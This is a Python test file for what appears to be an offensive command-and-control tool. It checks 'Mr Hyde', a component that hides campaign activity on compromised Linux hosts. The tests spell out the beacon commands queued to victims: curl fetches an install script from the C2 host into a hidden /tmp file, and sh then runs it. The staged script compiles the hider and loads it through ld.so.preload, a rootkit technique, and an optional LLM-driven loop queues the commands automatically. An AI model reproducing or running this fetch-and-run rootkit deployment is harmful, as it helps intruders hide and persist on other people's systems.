"""Mr Hyde campaign-hider contract: config gate, script staging and loop wiring."""

from __future__ import annotations

import json
from argparse import Namespace
from pathlib import Path

import pytest

import modules.beacon_loop as beacon_loop
import modules.mrhyde_deploy as mrhyde_deploy
import modules.orchestrator_config as orchestrator_config


@pytest.fixture()
def payload_store(monkeypatch):
    """In-memory payload so config reads stay sandboxed."""
    store = {"payload": {"rhost": "127.0.0.1"}}

    def _load(target=None):
        return dict(store["payload"])

    import core.config

    monkeypatch.setattr(core.config, "load_payload", _load)
    orchestrator_config.reload()
    yield store
    orchestrator_config.reload()


@pytest.fixture()
def sessions_with_binary(tmp_path: Path) -> Path:
    """Sessions directory carrying the compiled hider object."""
    (tmp_path / "mrhyde.so").write_bytes(b"\x7fELF")
    return tmp_path


def _enable(store) -> None:
    store["payload"]["orchestrator"] = {"mrhyde": {"enabled": True}}


def test_config_defaults_to_disabled(payload_store):
    assert orchestrator_config.mrhyde_config() == {"enabled": False}


def test_payload_override_enables(payload_store):
    _enable(payload_store)
    assert orchestrator_config.mrhyde_config()["enabled"] is True


def test_ensure_binary_returns_existing_object(tmp_path: Path):
    binary = tmp_path / "mrhyde.so"
    binary.write_bytes(b"\x7fELF")
    assert mrhyde_deploy.ensure_binary(tmp_path, log_fn=lambda _line: None) == binary


def test_ensure_binary_without_source_reports_prepare_command(tmp_path: Path):
    lines: list[str] = []
    assert mrhyde_deploy.ensure_binary(tmp_path, log_fn=lines.append) is None
    assert any("c2 <victim-id>" in line for line in lines)


def test_ensure_binary_compiles_source_only(tmp_path: Path, monkeypatch):
    (tmp_path / "mrhyde.c").write_text("int x;\n")

    def _fake(argv, **_kwargs):
        Path(argv[argv.index("-o") + 1]).write_bytes(b"\x7fELF")
        return Namespace(returncode=0, stdout="", stderr="")

    monkeypatch.setattr("core.safe_exec.safe_run_argv", _fake)
    assert mrhyde_deploy.ensure_binary(tmp_path, log_fn=lambda _line: None) == tmp_path / "mrhyde.so"


def test_install_commands_stage_script_and_return_fetch_run(sessions_with_binary: Path):
    payload = {"lhost": "10.0.0.5", "c2_port": "4444", "beacon_http_transport": False}
    commands = mrhyde_deploy.install_commands(sessions_with_binary, payload=payload, log_fn=lambda _line: None)
    assert len(commands) == 2
    assert commands[0] == ("curl -sk https://10.0.0.5:4444/s/mrhyde_install.sh -o /tmp/.mrhyde_install.sh")
    assert commands[1] == "sh /tmp/.mrhyde_install.sh"
    script = (sessions_with_binary / "mrhyde_install.sh").read_text()
    assert "B=https://10.0.0.5:4444/s;" in script
    assert mrhyde_deploy.REMOTE_PATH in script
    assert "ld.so.preload" in script
    assert script.startswith("#!/bin/sh\n")


def test_install_commands_honour_http_transport(sessions_with_binary: Path):
    payload = {"lhost": "10.0.0.5", "http_port": "8080", "beacon_http_transport": True}
    commands = mrhyde_deploy.install_commands(sessions_with_binary, payload=payload, log_fn=lambda _line: None)
    assert "http://10.0.0.5:8080/s/mrhyde_install.sh" in commands[0]


def test_install_commands_source_only_still_stage(tmp_path: Path):
    (tmp_path / "mrhyde.c").write_text("int x;\n")

    def _fake(_argv, **_kwargs):
        return Namespace(returncode=1, stdout="", stderr="boom")

    import core.safe_exec

    original = core.safe_exec.safe_run_argv
    core.safe_exec.safe_run_argv = _fake
    try:
        commands = mrhyde_deploy.install_commands(tmp_path, payload={}, log_fn=lambda _line: None)
    finally:
        core.safe_exec.safe_run_argv = original
    assert len(commands) == 2
    assert "gcc -std=gnu99 -D_GNU_SOURCE" in (tmp_path / "mrhyde_install.sh").read_text()


def test_install_commands_empty_without_artifacts(tmp_path: Path):
    assert mrhyde_deploy.install_commands(tmp_path, payload={}, log_fn=lambda _line: None) == []


def test_deploy_commands_gated_by_config(sessions_with_binary: Path, payload_store):
    assert mrhyde_deploy.deploy_commands([], sessions_with_binary, log_fn=lambda _line: None) == []


def test_deploy_commands_skip_when_ledger_has_all(sessions_with_binary: Path, payload_store):
    _enable(payload_store)
    queued = [
        "curl -sk https://x/s/mrhyde_install.sh -o /tmp/.mrhyde_install.sh",
        "sh /tmp/.mrhyde_install.sh",
    ]
    assert mrhyde_deploy.deploy_commands(queued, sessions_with_binary, log_fn=lambda _line: None) == []


def test_deploy_commands_renders_when_enabled(sessions_with_binary: Path, payload_store):
    payload_store["payload"].update({"lhost": "10.0.0.5", "c2_port": "4444"})
    _enable(payload_store)
    commands = mrhyde_deploy.deploy_commands([], sessions_with_binary, log_fn=lambda _line: None)
    assert len(commands) == 2
    assert "https://10.0.0.5:4444/s/mrhyde_install.sh" in commands[0]


def test_loop_queues_mrhyde_once_on_linux(tmp_path: Path, payload_store, monkeypatch):
    payload_store["payload"].update({"lhost": "10.0.0.5", "c2_port": "4444"})
    _enable(payload_store)
    (tmp_path / "mrhyde.so").write_bytes(b"\x7fELF")
    queued: list[tuple[str, str]] = []
    ledger: list[list[str]] = []
    monkeypatch.setattr(
        beacon_loop,
        "queue_beacon_command",
        lambda client_id, command, sessions_dir=None: queued.append((client_id, command)) or True,
    )
    monkeypatch.setattr(beacon_loop, "save_plan_ledger", lambda _cid, rows, _dir: ledger.append(list(rows)))
    current: list[str] = []
    beacon_loop._queue_mrhyde_once("b1", "linux", tmp_path, current, lambda _line: None)
    assert len(queued) == 2
    assert current == [command for _cid, command in queued]
    assert ledger == [current]
    beacon_loop._queue_mrhyde_once("b1", "linux", tmp_path, current, lambda _line: None)
    assert len(queued) == 2


def test_loop_skips_mrhyde_on_windows(tmp_path: Path, payload_store, monkeypatch):
    _enable(payload_store)
    monkeypatch.setattr(
        beacon_loop,
        "queue_beacon_command",
        lambda *_args, **_kwargs: pytest.fail("must not queue on windows"),
    )
    beacon_loop._queue_mrhyde_once("b1", "windows", tmp_path, [], lambda _line: None)


def test_run_loop_honours_mrhyde_disabled(tmp_path: Path, payload_store, monkeypatch):
    _enable(payload_store)
    sessions = tmp_path / "sessions"
    sessions.mkdir()
    (sessions / "b1.records.jsonl").write_text(
        json.dumps({"client_id": "b1", "client": "linux", "command": "id", "output": "uid=0(root)"}) + "\n",
        encoding="utf-8",
    )
    monkeypatch.setattr(
        beacon_loop,
        "_queue_mrhyde_once",
        lambda *_args, **_kwargs: pytest.fail("mrhyde must stay off when disabled"),
    )
    report = beacon_loop.run_beacon_loop(
        beacon_loop.BeaconLoopConfig(
            client_id="b1",
            rounds=1,
            round_interval_s=0.0,
            llm_enabled=False,
            mrhyde_enabled=False,
        ),
        log=lambda _line: None,
        sleep=lambda _seconds: None,
        sessions_dir=sessions,
    )
    assert report.verdict == "success"
